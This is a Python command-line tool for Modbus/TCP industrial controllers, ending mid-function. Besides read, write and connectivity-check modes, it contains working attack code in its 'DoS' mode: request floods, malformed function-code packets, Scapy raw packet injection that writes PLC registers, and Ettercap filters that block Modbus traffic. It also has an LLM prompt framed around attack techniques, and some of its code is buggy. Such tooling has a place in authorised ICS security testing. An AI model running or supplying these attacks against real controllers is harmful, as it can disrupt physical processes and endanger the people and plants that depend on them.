#!/usr/bin/env python3

import argparse
import time
from pymodbus.client import ModbusTcpClient
from pymodbus.exceptions import ModbusException
import sys
import subprocess
import threading
import requests

RED = '\033[91m'
GREEN = '\033[92m'
RESET = '\033[0m'

MODBUS_FUNC_CODES = {
    0x01: 'Read Coils',
    0x02: 'Read Discrete Inputs',
    0x03: 'Read Holding Registers',
    0x04: 'Read Input Registers',
    0x05: 'Write Single Coil',
    0x06: 'Write Single Register',
    0x0F: 'Write Multiple Coils',
    0x10: 'Write Multiple Registers',
}

def parse_decimal_address(addr_str):
    word, bit = map(int, addr_str.split('.'))
    return word * 8 + bit

def parse_range(range_str, bit_style):
    if bit_style == "decimal" and "." in range_str:
        start_str, end_str = range_str.split('-')
        start = parse_decimal_address(start_str)
        end = parse_decimal_address(end_str)
    else:
        start, end = map(int, range_str.split('-'))
    return start, end

def read_range(client, fc, start, end):
    count = end - start + 1
    try:
        if fc == "coils" or fc.lower() == "qx":
            result = client.read_coils(address=start, count=count, slave=1)
            return result.bits if result and hasattr(result, "bits") else None
        elif fc == "discrete_inputs" or fc.lower() == "ix":
            result = client.read_discrete_inputs(address=start, count=count, slave=1)
            return result.bits if result and hasattr(result, "bits") else None
        elif fc == "holding_registers" or fc.lower() == "qw":
            result = client.read_holding_registers(address=start, count=count, slave=1)
            return result.registers if result and hasattr(result, "registers") else None
        elif fc == "input_registers" or fc.lower() == "iw":
            result = client.read_input_registers(address=start, count=count, slave=1)
            return result.registers if result and hasattr(result, "registers") else None
    except ModbusException as e:
        print(f"[!] Modbus exception: {e}")
    return None

def read_single(client, fc, address):
    return read_range(client, fc, address, address)

def write_value(client, fc, address, value):
    try:
        # Accept 'true'/'false'/'on'/'off' as well as 1/0 for coils
        if fc == "coils" or fc.lower() == "qx":
            if isinstance(value, str):
                v = value.strip().lower()
                if v in ['true', 'on', '1']:
                    value = True
                elif v in ['false', 'off', '0']:
                    value = False
                else:
                    # fallback: try to convert to int then bool
                    value = bool(int(value))
            result = client.write_coil(address=address, value=bool(value), slave=1)
        elif fc == "holding_registers" or fc.lower() == "qw":
            result = client.write_register(address=address, value=int(value), slave=1)
        else:
            print("[!] Writing only supported for 'coils[QX]' and 'holding_registers[QW]'")
            return None
        return result
    except Exception as e:
        print(f"[!] Write error: {e}")
        return None

def format_address(fc, base_addr, offset, decimal_bit_style, original=None):
    if original:
        return original
    full_addr = base_addr + offset
    if fc in ["coils", "discrete_inputs"] and decimal_bit_style:
        prefix = "%QX" if fc in ["coils", "qx"] else "%IX"
        return f"{prefix}{full_addr // 8}.{full_addr % 8}"
    elif fc in ["holding_registers", "qw"]:
        return f"%QW{full_addr}"
    elif fc in ["input_registers", "iw"]:
        return f"%IW{full_addr}"
    return str(full_addr)

def read_multiple(client, fc, addresses):
    results = []
    for addr in addresses:
        val = read_single(client, fc, addr)
        results.append(val[0] if val else None)
    return results

def write_multiple(client, fc, address_value_pairs):
    results = []
    for addr, val in address_value_pairs:
        result = write_value(client, fc, addr, val)
        results.append(result)
    return results

def debug_print(debug, *args, **kwargs):
    if debug:
        print('[DEBUG]', *args, **kwargs)

def build_modbus_expert_prompt(user_message, context=None):
    prompt = (
        "You are an expert in industrial control systems (ICS) and Modbus protocol, including Modbus security and attack techniques.\n\n"
        "A user is interacting with a Python Modbus tool that can perform both normal operations (read/write/check) and security testing (e.g., pentesting, red teaming, or incident response).\n\n"
        "Below is the latest user message or error, along with any relevant context.\n"
        "<--- BEGIN CONTEXT --->\n"
        f"{user_message}\n"
    )
    if context:
        prompt += f"{context}\n"
    prompt += (
        "<--- END CONTEXT --->\n\n"
        "Please do the following:\n"
        "- If this is a technical error, explain the most likely causes and suggest how to fix or investigate it.\n"
        "- If this is a question about Modbus or Modbus attacks, provide a concise, technically accurate answer.\n"
        "- If the context suggests a security scenario (e.g., MITM, replay, fuzzing, unauthorized access), explain possible attack/defense vectors and best practices.\n"
        "- Keep your answer concise and actionable, but include technical details where helpful.\n\n"
        "Respond as an ICS/OT security expert."
    )
    return prompt

def query_llm_for_suggestion(error_message, context=None, debug=False, use_gpt2=False, use_ollama=False):
    # If neither is set, do nothing
    if not use_ollama and not use_gpt2:
        return
    # If both are set, prefer Ollama
    if use_ollama:
        use_gpt2 = False
    prompt = build_modbus_expert_prompt(error_message, context)
    if use_gpt2:
        if debug:
            print("[DEBUG] Using Hugging Face GPT-2 backend.")
            print("[DEBUG] Sending prompt to GPT-2:\n" + prompt)
        try:
            from transformers import pipeline
            generator = pipeline("text-generation", model="gpt2")
            suggestion = generator(prompt, max_length=200, num_return_sequences=1)[0]['generated_text'][len(prompt):].strip()
            print(f"\n[LLM Suggestion] {suggestion}\n")
        except Exception as e:
            print(f"[!] Could not get suggestion from GPT-2: {e}")
    else:
        if debug:
            print("[DEBUG] Using Ollama backend.")
            print("[DEBUG] Sending prompt to Ollama:\n" + prompt)
        try:
            import requests
            response = requests.post(
                "http://localhost:11434/api/generate",
                json={"model": "mistral-nemo:12b", "prompt": prompt, "stream": False},
                timeout=60
            )
            if debug:
                print(f"[DEBUG] Ollama raw response: {response.text}")
            if response.ok:
                data = response.json()
                suggestion = data.get("response") or data.get("message")
                if suggestion:
                    print(f"\n[LLM Suggestion] {suggestion.strip()}\n")
        except Exception as e:
            print(f"[!] Could not get suggestion from Ollama: {e}")

def run_read_mode(args):
    import random
    fc = args.type.lower()
    debug = getattr(args, 'ai_debug', False)
    if fc not in ["coils", "discrete_inputs", "holding_registers", "input_registers", "qx", "ix", "qw", "iw"]:
        print(f"[!] Unsupported read type: {fc}")
        return

    decimal_bit = args.bit_address_style == "decimal"
    original_address = None
    addresses = None
    start = None
    end = None
    prev_values = None
    monitor = hasattr(args, 'monitor') and args.monitor
    loop = (hasattr(args, 'interval') and args.interval > 1) or monitor
    unchanged_since = None
    if hasattr(args, 'addresses') and args.addresses:
        # Parse comma-separated addresses
        addresses = []
        for addr in args.addresses.split(','):
            addr = addr.strip()
            if decimal_bit and '.' in addr:
                parsed = parse_decimal_address(addr)
                debug_print(debug, f"Parsed address {addr} -> {parsed}")
                addresses.append(parsed)
            else:
                parsed = int(addr)
                debug_print(debug, f"Parsed address {addr} -> {parsed}")
                addresses.append(parsed)
    if args.range:
        start_str, end_str = args.range.split('-')
        start, end = parse_range(args.range, args.bit_address_style)
        debug_print(debug, f"Parsed range {args.range} -> {start}-{end}")
    elif args.address and not addresses:
        original_address = args.address
        if decimal_bit and '.' in args.address:
            start = parse_decimal_address(args.address)
            debug_print(debug, f"Parsed address {args.address} -> {start}")
        else:
            start = int(args.address)
            debug_print(debug, f"Parsed address {args.address} -> {start}")
        end = start
    else:
        if not addresses:
            print("[!] Either --range, --address, or --addresses is required in read mode")
            return

    # Parse ips into list of (ip, port)
    ip_ports = []
    for entry in args.ips.split(','):
        entry = entry.strip()
        if not entry:
            continue
        if ':' in entry:
            ip, port = entry.split(':', 1)
            ip_ports.append((ip, int(port)))
        else:
            ip_ports.append((entry, 502))

    # Assign a color to each ip:port
    COLOR_CODES = [
        '\033[91m', # red
        '\033[92m', # green
        '\033[93m', # yellow
        '\033[94m', # blue
        '\033[95m', # magenta
        '\033[96m', # cyan
        '\033[35m', # purple
        '\033[36m', # light cyan
        '\033[33m', # orange/yellow
        '\033[32m', # light green
        '\033[31m', # light red
        '\033[34m', # light blue
    ]
    RESET = '\033[0m'
    random.shuffle(COLOR_CODES)
    color_map = {}
    for idx, (ip, port) in enumerate(ip_ports):
        color_map[(ip, port)] = COLOR_CODES[idx % len(COLOR_CODES)]

    modbus_type_names = {
        'coils': 'Coil',
        'qx': 'Coil',
        'discrete_inputs': 'Discrete Input',
        'ix': 'Discrete Input',
        'holding_registers': 'Holding Register',
        'qw': 'Holding Register',
        'input_registers': 'Input Register',
        'iw': 'Input Register',
    }
    type_name = modbus_type_names.get(fc, fc.upper())
    print(f"[i] Reading {fc.upper()} from {len(ip_ports)} device(s)")

    try:
        printed_status = set()
        prev_values_map = {}
        unchanged_since_map = {}
        last_change_time = time.time()
        while True:
            any_change = False
            for ip, port in ip_ports:
                color = color_map[(ip, port)]
                client = ModbusTcpClient(host=ip, port=port)
                debug_print(debug, f"Connecting to {ip}:{port}")
                if not client.connect():
                    print(f"{color}[!] Cannot connect to PLC at {ip}:{port}{RESET}")
                    query_llm_for_suggestion(f"Cannot connect to PLC at {ip}:{port}", context=f"read args: {args}", debug=getattr(args, 'ai_debug', False), use_gpt2=getattr(args, 'use_gpt2', False), use_ollama=getattr(args, 'use_ollama', False))
                    continue
                if (ip, port) not in printed_status:
                    print(f"[+] Connected to {ip}:{port}")
                    print(f"{color}[i] Reading {fc.upper()} from {ip}:{port}{RESET}")
                    printed_status.add((ip, port))
                changed = False
                now = time.time()
                # Use per-device state
                prev_values = prev_values_map.get((ip, port), None)
                unchanged_since = unchanged_since_map.get((ip, port), None)
                if addresses:
                    debug_print(debug, f"Reading addresses: {addresses}")
                    values = read_multiple(client, fc, addresses)
                    changed_indices = []
                    if prev_values is not None:
                        for idx, (prev, curr) in enumerate(zip(prev_values, values)):
                            if prev != curr:
                                changed_indices.append(idx)
                    else:
                        changed_indices = list(range(len(values)))
                    if prev_values is not None and values == prev_values and loop:
                        if unchanged_since is None:
                            unchanged_since = now
                        seconds = max(seconds, int(now - unchanged_since))
                    else:
                        unchanged_since = now
                        debug_print(debug, f"Read result: {values}")
                        if changed_indices:
                            if prev_values is not None:
                                print(f"\nChange detected for {ip}:{port}:")
                                any_change = True
                            for idx in changed_indices:
                                addr = args.addresses.split(',')[idx]
                                val = values[idx]
                                formatted_addr = format_address(fc, int(addresses[idx]), 0, decimal_bit)
                                print(f"{color}{ip}:{port} {formatted_addr} -> {val}{RESET}")
                            changed = True
                    prev_values_map[(ip, port)] = values.copy()
                    unchanged_since_map[(ip, port)] = unchanged_since
                else:
                    values = read_range(client, fc, start, end)
                    if (start is not None) and (end is not None) and (start == end):
                        current_val = values[0] if values is not None and len(values) > 0 else None
                        if prev_values is not None and current_val == prev_values and loop:
                            if unchanged_since is None:
                                unchanged_since = now
                            seconds = max(seconds, int(now - unchanged_since))
                        else:
                            unchanged_since = now
                            debug_print(debug, f"Reading range: {start}-{end}")
                            debug_print(debug, f"Read result: {current_val}")
                            formatted_addr = format_address(fc, start, 0, decimal_bit)
                            print(f"{color}{ip}:{port} {formatted_addr} -> {current_val}{RESET}")
                            any_change = True
                            changed = True
                        prev_values_map[(ip, port)] = current_val
                        unchanged_since_map[(ip, port)] = unchanged_since
                    else:
                        if prev_values is not None and values == prev_values and loop:
                            if unchanged_since is None:
                                unchanged_since = now
                            seconds = max(seconds, int(now - unchanged_since))
                        else:
                            unchanged_since = now
                            debug_print(debug, f"Reading range: {start}-{end}")
                            debug_print(debug, f"Read result: {values}")
                            for i, val in enumerate(values):
                                if decimal_bit and '.' in (start_str if 'start_str' in locals() else ""):
                                    word, bit = map(int, start_str.split('.'))
                                    total_bit = word * 8 + bit + i
                                    label = f"{(total_bit // 8)}.{total_bit % 8}"
                                formatted_addr = format_address(fc, start, i, decimal_bit)
                                print(f"{color}{ip}:{port} {formatted_addr} -> {val}{RESET}")
                            any_change = True
                            changed = True
                        prev_values_map[(ip, port)] = values.copy() if values is not None else prev_values
                        unchanged_since_map[(ip, port)] = unchanged_since
                client.close()
            # Print a single no-change message if nothing changed for any device/address
            if any_change:
                last_change_time = time.time()  # Reset global last change time
            if not any_change and loop:
                seconds = int(time.time() - last_change_time)
                print(f"\rNo change for {seconds} seconds", end='', flush=True)
            if not loop:
                break
            time.sleep(args.interval)
    except Exception as e:
        print(f"[!] Exception: {e}")
        query_llm_for_suggestion(str(e), context=f"read args: {args}", debug=getattr(args, 'ai_debug', False), use_gpt2=getattr(args, 'use_gpt2', False), use_ollama=getattr(args, 'use_ollama', False))
    finally:
        print()  # for clean newline after status

def run_write_mode(args):
    import random
    fc = args.type.lower()
    debug = getattr(args, 'ai_debug', False)
    if fc not in ["coils", "holding_registers", "qx", "qw"]:
        print(f"[!] Writing only supported for 'coil' and 'holding_registers'")
        return

    decimal_bit = args.bit_address_style == "decimal"
    address_value_pairs = None
    if hasattr(args, 'addresses') and args.addresses:
        # Parse comma-separated address:value pairs
        address_value_pairs = []
        for pair in args.addresses.split(','):
            addr, val = pair.strip().split(':')
            # Only use bit-style parsing for coils and discrete_inputs
            if fc in ["coils", "discrete_inputs", "qx", "ix"] and decimal_bit and '.' in addr:
                parsed = parse_decimal_address(addr)
                debug_print(debug, f"Parsed address {addr} -> {parsed}")
                addr = parsed
            else:
                parsed = int(addr)
                debug_print(debug, f"Parsed address {addr} -> {parsed}")
                addr = parsed
            address_value_pairs.append((addr, val))
    elif hasattr(args, 'address') and args.address:
        # Single address:value pair
        addr, val = args.address.strip().split(':')
        # Only use bit-style parsing for coils and discrete_inputs
        if fc in ["coils", "discrete_inputs", "qx", "ix"] and decimal_bit and '.' in addr:
            parsed = parse_decimal_address(addr)
            debug_print(debug, f"Parsed address {addr} -> {parsed}")
            addr = parsed
        else:
            parsed = int(addr)
            debug_print(debug, f"Parsed address {addr} -> {parsed}")
            addr = parsed
        address_value_pairs = [(addr, val)]
    else:
        print("[!] Either --address or --addresses is required in write mode")
        return

    # Parse ips into list of (ip, port)
    ip_ports = []
    for entry in args.ips.split(','):
        entry = entry.strip()
        if not entry:
            continue
        if ':' in entry:
            ip, port = entry.split(':', 1)
            ip_ports.append((ip, int(port)))
        else:
            ip_ports.append((entry, 502))

    # Assign a color to each ip:port
    COLOR_CODES = [
        '\033[91m', # red
        '\033[92m', # green
        '\033[93m', # yellow
        '\033[94m', # blue
        '\033[95m', # magenta
        '\033[96m', # cyan
        '\033[35m', # purple
        '\033[36m', # light cyan
        '\033[33m', # orange/yellow
        '\033[32m', # light green
        '\033[31m', # light red
        '\033[34m', # light blue
    ]
    RESET = '\033[0m'
    random.shuffle(COLOR_CODES)
    color_map = {}
    for idx, (ip, port) in enumerate(ip_ports):
        color_map[(ip, port)] = COLOR_CODES[idx % len(COLOR_CODES)]

    try:
        while True:
            for ip, port in ip_ports:
                color = color_map[(ip, port)]
                client = ModbusTcpClient(host=ip, port=port)
                debug_print(debug, f"Connecting to {ip}:{port}")
                if not client.connect():
                    print(f"{color}[!] Cannot connect to PLC at {ip}:{port}{RESET}")
                    query_llm_for_suggestion(f"Cannot connect to PLC at {ip}:{port}", context=f"write args: {args}", debug=getattr(args, 'ai_debug', False), use_gpt2=getattr(args, 'use_gpt2', False), use_ollama=getattr(args, 'use_ollama', False))
                    continue
                print(f"[+] Connected to {ip}:{port}")
                print(f"{color}[i] Writing {fc.upper()} to {ip}:{port}{RESET}")
                if address_value_pairs:
                    debug_print(debug, f"Writing: {address_value_pairs}")
                    results = write_multiple(client, fc, address_value_pairs)
                    debug_print(debug, f"Write results: {results}")
                    for idx, ((addr, val), result) in enumerate(zip(address_value_pairs, results)):
                        label = format_address(fc, addr, 0, decimal_bit)
                        if result and not result.isError():
                            debug_print(debug, f"Write to {addr} value {val} succeeded: {result}")
                            print(f"{color}{ip}:{port} {label} -> {val}{RESET}")
                            # --- Read-back verification ---
                            print(f"{color}[i] Reading {fc.upper()} from {ip}:{port}{RESET}")
                            verify_addr = addr
                            read_val = None
                            if fc in ["coils", "qx"]:
                                read_val = read_single(client, fc, verify_addr)
                                if read_val is not None:
                                    read_val = read_val[0]
                            elif fc in ["holding_registers", "qw"]:
                                read_val = read_single(client, fc, verify_addr)
                                if read_val is not None:
                                    read_val = read_val[0]
                            print(f"{color}{ip}:{port} {label} -> {read_val}{RESET}")
                            if read_val is not None:
                                if str(int(bool(read_val))) == str(int(val)) or str(read_val) == str(val):
                                    print(f"    {color}[✓] Verified: Value is now {read_val}{RESET}")
                                else:
                                    print(f"    {color}[!] Warning: Value is {read_val} (expected {val}) - write may not have taken effect!{RESET}")
                            else:
                                print(f"    {color}[!] Could not read back value for verification.{RESET}")
                            # --- End read-back verification ---
                        else:
                            debug_print(debug, f"Write to {addr} value {val} failed: {result}")
                client.close()
            if not getattr(args, 'loop', False):
                break
            time.sleep(args.interval)
    except Exception as e:
        print(f"[!] Exception: {e}")
        query_llm_for_suggestion(str(e), context=f"write args: {args}", debug=getattr(args, 'ai_debug', False), use_gpt2=getattr(args, 'use_gpt2', False), use_ollama=getattr(args, 'use_ollama', False))
    finally:
        # Remove any leftover single-IP client creation
        # (No need to create client = ModbusTcpClient(host=args.ip, port=args.port) outside the loop)
        # All client creation is now inside the for ip, port in ip_ports loop.
        pass

def run_check_mode(args):
    import random
    # Parse ips into list of (ip, port)
    ip_ports = []
    for entry in args.ips.split(','):
        entry = entry.strip()
        if not entry:
            continue
        if ':' in entry:
            ip, port = entry.split(':', 1)
            ip_ports.append((ip, int(port)))
        else:
            ip_ports.append((entry, 502))

    # Assign a color to each ip:port
    COLOR_CODES = [
        '\033[91m', # red
        '\033[92m', # green
        '\033[93m', # yellow
        '\033[94m', # blue
        '\033[95m', # magenta
        '\033[96m', # cyan
        '\033[35m', # purple
        '\033[36m', # light cyan
        '\033[33m', # orange/yellow
        '\033[32m', # light green
        '\033[31m', # light red
        '\033[34m', # light blue
    ]
    RESET = '\033[0m'
    random.shuffle(COLOR_CODES)
    color_map = {}
    for idx, (ip, port) in enumerate(ip_ports):
        color_map[(ip, port)] = COLOR_CODES[idx % len(COLOR_CODES)]

    try:
        for ip, port in ip_ports:
            color = color_map[(ip, port)]
            client = ModbusTcpClient(host=ip, port=port)
            print(f"[*] Checking connectivity to {ip}:{port} ...")
            if client.connect():
                print(f"{color}[✓] Successfully connected to {ip}:{port}{RESET}")
                client.close()
            else:
                print(f"{color}[!] Failed to connect to {ip}:{port}{RESET}")
                query_llm_for_suggestion(f"Failed to connect to {ip}:{port}", context=f"check args: {args}", debug=getattr(args, 'ai_debug', False), use_gpt2=getattr(args, 'use_gpt2', False), use_ollama=getattr(args, 'use_ollama', False))
    except Exception as e:
        print(f"[!] Exception: {e}")
        query_llm_for_suggestion(str(e), context=f"check args: {args}", debug=getattr(args, 'ai_debug', False), use_gpt2=getattr(args, 'use_gpt2', False), use_ollama=getattr(args, 'use_ollama', False))

def run_dos_mode(args):
    import random
    from pymodbus.client import ModbusTcpClient
    import threading
    import time
    import subprocess
    import tempfile
    import os
    # Scapy-based Modbus write single register attack
    if getattr(args, 'attack_type', None) == 'scapy-write-register':
        try:
            from scapy.all import IP, TCP, RandShort, send
            load_contrib("modbus")
            from scapy.contrib.modbus import ModbusADURequest, ModbusPDU06WriteSingleRegisterRequest
        except ImportError as e:
            print(f"[!] Scapy or modbus contrib not available: {e}")
            print("[!] Install with: pip install scapy scapy-modbus")
            return
        
        if not getattr(args, 'ips', None):
            print("[!] --ips is required for --attack-type scapy-write-register")
            return
        
        register_addr = getattr(args, 'register_address', None)
        register_val = getattr(args, 'register_value', None)
        unit_id = getattr(args, 'unit_id', 1)
        
        if register_addr is None or register_val is None:
            print("[!] --register-address and --register-value are required for scapy-write-register")
            return
        
        # Parse target IPs
        targets = []
        for entry in args.ips.split(','):
            entry = entry.strip()
            if not entry:
                continue
            if ':' in entry:
                ip, port = entry.split(':', 1)
                targets.append((ip.strip(), int(port)))
            else:
                targets.append((entry.strip(), 502))
        
        print(f"[+] Starting Scapy Modbus write single register attack")
        print(f"[+] Target register: {register_addr} with value: {register_val}")
        print(f"[+] Unit ID: {unit_id}")
        print(f"[+] Duration: {args.duration}s at {args.rate} req/s")
        print(f"[+] Targets: {', '.join([f'{ip}:{port}' for ip, port in targets])}")
        
        stop_event = threading.Event()
        start_time = time.time()
        sent_map = {(ip, port): 0 for (ip, port) in targets}
        errors_map = {(ip, port): 0 for (ip, port) in targets}
        
        def scapy_worker(ip, port):
            while not stop_event.is_set():
                try:
                    # Construct Modbus write single register request
                    modbus_request = ModbusADURequest(
                        transId=RandShort(), 
                        protoId=0, 
                        unitId=unit_id
                    ) / ModbusPDU06WriteSingleRegisterRequest(
                        registerAddr=register_addr, 
                        registerValue=register_val
                    )
                    
                    # Create packet with random source port
                    packet = IP(dst=ip) / TCP(dport=port, sport=RandShort()) / modbus_request
                    
                    # Send packet (no TCP handshake - raw packet injection)
                    send(packet, verbose=False)
                    sent_map[(ip, port)] += 1
                    
                except Exception as e:
                    errors_map[(ip, port)] += 1
                    if errors_map[(ip, port)] % 100 == 0:  # Log every 100 errors
                        print(f"[!] {ip}:{port} errors: {errors_map[(ip, port)]}")
                
                time.sleep(1.0 / args.rate)
        
        # Start worker threads for each target
        workers = []
        for ip, port in targets:
            print(f"[*] Starting worker for {ip}:{port}")
            t = threading.Thread(target=scapy_worker, args=(ip, port))
            t.daemon = True
            t.start()
            workers.append(t)
        
        try:
            while time.time() - start_time < args.duration:
                time.sleep(1)
                status = []
                for ip, port in targets:
                    status.append(f"{ip}:{port} Sent: {sent_map[(ip, port)]} | Errors: {errors_map[(ip, port)]}")
                print(" | ".join(status) + f" | Elapsed: {int(time.time()-start_time)}s", end='\r', flush=True)
        except KeyboardInterrupt:
            print("\n[!] Interrupted by user.")
        
        stop_event.set()
        for t in workers:
            t.join()
        
        print(f"\n[!] Scapy attack finished.")
        for ip, port in targets:
            print(f"{ip}:{port} Total sent: {sent_map[(ip, port)]}, errors: {errors_map[(ip, port)]}")
        return

    # Custom Ettercap filter mode
    if getattr(args, 'attack_type', None) == 'ettercap-filter':
        filter_path = getattr(args, 'filter_file', None)
        if not filter_path:
            print("[!] --filter-file is required for --attack-type ettercap-filter")
            return
        if not os.path.exists(filter_path):
            print(f"[!] Filter file not found: {filter_path}")
            return
        with tempfile.TemporaryDirectory() as tmpdir:
            compiled_path = f"{tmpdir}/custom_filter.ef"
            print(f"[+] Compiling filter with etterfilter: {filter_path}")
            try:
                subprocess.check_call(["etterfilter", filter_path, "-o", compiled_path])
            except Exception as e:
                print(f"[!] Error compiling filter: {e}")
                return
            print(f"[+] Running ettercap with compiled filter for {args.duration}s...")
            try:
                ettercap_cmd = ["sudo", "ettercap", "-T", "-q", "-F", compiled_path]
                if getattr(args, 'interface', None):
                    ettercap_cmd += ["-i", args.interface]
                ec_proc = subprocess.Popen(ettercap_cmd)
                time.sleep(args.duration)
                ec_proc.terminate()
                print("[+] Ettercap terminated.")
            except Exception as e:
                print(f"[!] Error running ettercap: {e}")
        return

    # Ettercap block mode
    if getattr(args, 'attack_type', None) == 'ettercap-block':
        if not getattr(args, 'ips', None):
            print("[!] --ips is required for --attack-type ettercap-block")
            return
        targets = [x.strip() for x in args.ips.split(',') if x.strip()]
        filter_lines = []
        for target in targets:
            if ':' in target:
                ip_str, port_str = target.split(':', 1)
                try:
                    port_num = int(port_str)
                except Exception:
                    print(f"[!] Invalid port in {target}")
                    continue
            else:
                ip_str = target
                port_num = 502
            ip_str = f"'{ip_str}'"
            # Block both directions
            filter_lines.append(f"if (ip.proto == TCP && ip.dst == {ip_str} && tcp.dst == {port_num}) {{\n   drop();\n   kill();\n}}")
            filter_lines.append(f"if (ip.proto == TCP && ip.src == {ip_str} && tcp.src == {port_num}) {{\n   drop();\n   kill();\n}}")
        filter_code = '\n'.join(filter_lines)
        print("[+] Generated Ettercap filter:\n" + filter_code)
        with tempfile.TemporaryDirectory() as tmpdir:
            filter_path = f"{tmpdir}/block_modbus.ecf"
            compiled_path = f"{tmpdir}/block_modbus.ef"
            with open(filter_path, 'w') as f:
                f.write(filter_code)
            print(f"[+] Compiling filter with etterfilter: {filter_path}")
            try:
                subprocess.check_call(["etterfilter", filter_path, "-o", compiled_path])
            except Exception as e:
                print(f"[!] Error compiling filter: {e}")
                return
            print(f"[+] Running ettercap with compiled filter for {args.duration}s...")
            try:
                # Run ettercap in text mode, as root, for the given duration
                ettercap_cmd = ["sudo", "ettercap", "-T", "-q" ,"-F", compiled_path]
                if getattr(args, 'interface', None):
                    ettercap_cmd += ["-i", args.interface]
                ec_proc = subprocess.Popen(ettercap_cmd)
                time.sleep(args.duration)
                ec_proc.terminate()
                print("[+] Ettercap terminated.")
            except Exception as e:
                print(f"[!] Error running ettercap: {e}")
        return
    # For other attack types, support multi-IP
    # Parse ips into list of (ip, port)
    ip_ports = []
    if hasattr(args, 'ips') and args.ips:
        for entry in args.ips.split(','):
            entry = entry.strip()
            if not entry:
                continue
            if ':' in entry:
                ip, port = entry.split(':', 1)
                ip_ports.append((ip, int(port)))
            else:
                ip_ports.append((entry, 502))
    else:
        print("[!] No IPs provided for DoS mode.")
        return
    # Assign a color to each ip:port
    COLOR_CODES = [
        '\033[91m', # red
        '\033[92m', # green
        '\033[93m', # yellow
        '\033[94m', # blue
        '\033[95m', # magenta
        '\033[96m', # cyan
        '\033[35m', # purple
        '\033[36m', # light cyan
        '\033[33m', # orange/yellow
        '\033[32m', # light green
        '\033[31m', # light red
        '\033[34m', # light blue
    ]
    RESET = '\033[0m'
    random.shuffle(COLOR_CODES)
    color_map = {}
    for idx, (ip, port) in enumerate(ip_ports):
        color_map[(ip, port)] = COLOR_CODES[idx % len(COLOR_CODES)]
    duration = args.duration
    rate = args.rate
    attack_type = args.attack_type
    mem_type = args.type.lower()
    decimal_bit = '.' in args.address if hasattr(args, 'address') else False
    address = None
    if mem_type in ["coils", "discrete_inputs", "qx", "ix"] and decimal_bit:
        address = parse_decimal_address(args.address)
    elif hasattr(args, 'address'):
        address = int(args.address)
    # For each IP, run the attack
    stop_event = threading.Event()
    start_time = time.time()
    sent_map = { (ip, port): 0 for (ip, port) in ip_ports }
    errors_map = { (ip, port): 0 for (ip, port) in ip_ports }
    def flood_worker(ip, port):
        color = color_map[(ip, port)]
        client = ModbusTcpClient(host=ip, port=port)
        if not client.connect():
            print(f"{color}[!] Cannot connect to PLC at {ip}:{port}{RESET}")
            return
        try:
            while not stop_event.is_set():
                try:
                    if attack_type == 'modbus-tcp-flood':
                        if mem_type in ["coils", "qx"]:
                            client.read_coils(address=address, count=args.count, slave=1)
                        elif mem_type in ["discrete_inputs", "ix"]:
                            client.read_discrete_inputs(address=address, count=args.count, slave=1)
                        elif mem_type in ["holding_registers", "qw"]:
                            client.read_holding_registers(address=address, count=args.count, slave=1)
                        elif mem_type in ["input_registers", "iw"]:
                            client.read_input_registers(address=address, count=args.count, slave=1)
                        else:
                            raise Exception("Unsupported memory type for DoS flood")
                        sent_map[(ip, port)] += 1
                    elif attack_type == 'invalid-func-code':
                        func_code = int(random.choice(args.invalid_codes.split(',')), 16)
                        transaction_id = random.randint(0, 0xffff)
                        protocol_id = 0
                        length = 6
                        unit_id = 1
                        count = args.count
                        mbap = transaction_id.to_bytes(2, 'big') + protocol_id.to_bytes(2, 'big') + length.to_bytes(2, 'big') + unit_id.to_bytes(1, 'big')
                        pdu = func_code.to_bytes(1, 'big') + address.to_bytes(2, 'big') + count.to_bytes(2, 'big')
                        raw = mbap + pdu
                        import socket
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        sock.connect((ip, port))
                        sock.sendall(raw)
                        try:
                            sock.recv(1024)
                        except Exception:
                            pass
                        sock.close()
                        sent_map[(ip, port)] += 1
                except Exception:
                    errors_map[(ip, port)] += 1
                time.sleep(1.0 / rate)
        finally:
            client.close()
    print(f"[*] Starting DoS attack: {attack_type} on {len(ip_ports)} device(s) for {duration}s at {rate} req/s...")
    workers = []
    for ip, port in ip_ports:
        color = color_map[(ip, port)]
        print(f"[*] Target: {ip}:{port}")
        t = threading.Thread(target=flood_worker, args=(ip, port))
        t.start()
        workers.append(t)
    try:
        while time.time() - start_time < duration:
            time.sleep(1)
            status = []
            for ip, port in ip_ports:
                color = color_map[(ip, port)]
                status.append(f"{color}{ip}:{port} Sent: {sent_map[(ip, port)]} | Errors: {errors_map[(ip, port)]}{RESET}")
            print(" | ".join(status) + f" | Elapsed: {int(time.time()-start_time)}s", end='\r', flush=True)
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.")
    stop_event.set()
    for t in workers:
        t.join()
    print(f"\n[!] DoS attack finished.")
    for ip, port in ip_ports:
        color = color_map[(ip, port)]
        print(f"{color}{ip}:{port} Total sent: {sent_map[(ip, port)]}, errors: {errors_map[(ip, port)]}{RESET}")

modbus_type_info = '''
Modbus Data Types:
  Coils (QX):              Single bit (Boolean: 0/1, true/false)
  Discrete Inputs (IX):    Single bit (Boolean: 0/1, true/false) [Read-Only]
  Holding Registers (QW):  16-bit unsigned integer (0-65535)
  Input Registers (IW):    16-bit unsigned integer (0-65535) [Read-Only]
'''

def get_coil_address(coil_number, starting_byte=100):
    """
    Returns the %QX address of a coil based on the coil number (0-based).

    Parameters:
    - coil_number (int): The 0-based index of the coil (e.g., 0 for first coil).
    - starting_byte (int): The starting byte address (default is 100).

    Returns:
    - str: Address in %QX<Byte>.<Bit> format
    """
    if coil_number < 0:
        raise ValueError("Coil number must be 0 or greater.")
    bit_index = coil_number  # Already 0-based
    byte_offset = bit_index // 8
    bit_position = bit_index % 8
    byte_address = starting_byte + byte_offset
    return f"%QX{byte_address}.{bit_position}"

def get_holding_register_address(register_number, starting_address=100):
    """
    Returns the %QW address of a holding register based on the register number (0-based).

    Parameters:
    - register_number (int): The 0-based index of the register (e.g., 0 for first register).
    - starting_address (int): The starting register address (default is 100).

    Returns:
    - str: Address in %QW<Register> format
    """
    if register_number < 0:
        raise ValueError("Register number must be 0 or greater.")
    reg_address = starting_address + register_number
    return f"%QW{reg_address}"

def get_discrete_input_address(input_number, starting_byte=100):
    """
    Returns the %IX address of a discrete input based on the input number (0-based).

    Parameters:
    - input_number (int): The 0-based index of the discrete input (e.g., 0 for first input).
    - starting_byte (int): The starting byte address (default is 100).

    Returns:
    - str: Address in %IX<Byte>.<Bit> format
    """
    if input_number < 0:
        raise ValueError("Discrete input number must be 0 or greater.")
    bit_index = input_number  # Already 0-based
    byte_offset = bit_index // 8
    bit_position = bit_index % 8
